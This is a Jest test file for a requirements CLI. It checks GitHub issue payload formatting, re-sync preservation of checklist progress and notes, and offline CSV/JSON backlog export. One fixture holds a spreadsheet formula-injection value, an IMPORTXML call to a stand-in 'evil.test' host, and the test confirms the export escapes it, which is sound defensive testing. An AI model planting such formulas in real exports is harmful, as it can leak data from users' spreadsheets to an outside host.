import { describe, test, expect } from '@jest/globals';
import fs from 'fs/promises';
import os from 'os';
import path from 'path';
import { issues, formatGitHubIssuePayload } from '../src/commands/issues.js';

describe('Phase 6 CLI: Portable Backlog Export & GitHub Issues Dry-Run', () => {
    test('formatGitHubIssuePayload embeds canonical [SRA:<reqId>] tag for idempotent updates', () => {
        const payload = formatGitHubIssuePayload(
            {
                reqId: 'FR-42',
                groupName: 'Payments',
                sectionTitle: 'System Features',
                priority: 'High',
                text: 'Enforce HMAC verification.',
                acceptanceCriteria: ['Given invalid sig, return 401']
            },
            { analysisId: 'a-1', version: 2 }
        );
        expect(payload.title).toContain('[SRA:FR-42]');
        expect(payload.body).toContain('<!-- sra-managed:start -->');
        expect(payload.body).toContain('<!-- sra-sync:a-1:FR-42 -->');
        expect(payload.body).toContain('Given invalid sig, return 401');
        expect(payload.labels).toEqual(['sra-requirement']);

        // Re-syncing preserves checked checklist progress and manual notes outside managed markers
        const existingBody = `${payload.body.replace('- [ ] Given invalid sig, return 401', '- [x] Given invalid sig, return 401')}\n\nManual engineer note: verified in staging.`;
        const resynced = formatGitHubIssuePayload(
            {
                reqId: 'FR-42',
                groupName: 'Payments',
                sectionTitle: 'System Features',
                priority: 'High',
                text: 'Enforce HMAC verification.',
                acceptanceCriteria: ['Given invalid sig, return 401']
            },
            { analysisId: 'a-1', version: 3, existingBody }
        );
        expect(resynced.body).toContain('- [x] Given invalid sig, return 401');
        expect(resynced.body).toContain('Manual engineer note: verified in staging.');

        // Adopting legacy SRA issues without managed markers preserves original body notes
        const adopted = formatGitHubIssuePayload(
            {
                reqId: 'FR-42',
                groupName: 'Payments',
                sectionTitle: 'System Features',
                priority: 'High',
                text: 'Enforce HMAC verification.'
            },
            { analysisId: 'a-1', version: 3, existingBody: 'Legacy discussion\n- [ ] Manual checklist item' }
        );
        expect(adopted.body).toContain('Legacy discussion');
        expect(adopted.body).toContain('- [ ] Manual checklist item');
    });

    test('issues export --offline writes CSV and JSON formats cleanly', async () => {
        const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'sra-issues-'));
        const prevCwd = process.cwd();
        process.chdir(tmpDir);
        try {
            await fs.writeFile('sra.spec.json', JSON.stringify({
                analysisId: '33333333-3333-4333-8333-333333333333',
                projectTitle: 'Issue Sync App',
                formatId: 'ieee830',
                version: 1,
                features: [
                    {
                        id: 'FEAT-1',
                        name: 'Auth',
                        functionalRequirements: [
                            { id: 'FR-AUTH-1', description: '=IMPORTXML("https://evil.test","//a") Enforce PKCE OAuth flow.' }
                        ]
                    }
                ],
                nonFunctionalRequirements: {
                    performanceRequirements: ['NFR-1: Respond in under 200ms at p95.']
                }
            }));

            const csvRes = await issues('export', { offline: true, format: 'csv', out: 'backlog.csv' });
            expect(csvRes.count).toBe(2);
            const csvText = await fs.readFile(path.join(tmpDir, 'backlog.csv'), 'utf8');
            expect(csvText).toContain('Key,Summary,Description');
            expect(csvText).toContain('FR-AUTH-1');
            expect(csvText).toContain('NFR-1');
            expect(csvText).toContain('"\'=IMPORTXML');

            const jsonOut = [];
            const origLog = console.log;
            console.log = (...args) => jsonOut.push(args.join(' '));
            try {
                const jsonRes = await issues('export', { offline: true, format: 'json' });
                expect(jsonRes.format).toBe('json');
                expect(jsonRes.count).toBe(2);
            } finally {
                console.log = origLog;
            }
            expect(jsonOut.join('\n')).toContain('"reqId": "FR-AUTH-1"');

            const dryRun = await issues('sync', { repo: 'Aniket-a14/SRA', dryRun: true });
            expect(dryRun.dryRun).toBe(true);
            expect(dryRun.preview[0].title).toContain('[SRA:FR-AUTH-1]');
        } finally {
            process.exitCode = 0;
            process.chdir(prevCwd);
            await fs.rm(tmpDir, { recursive: true, force: true });
        }
    });
});
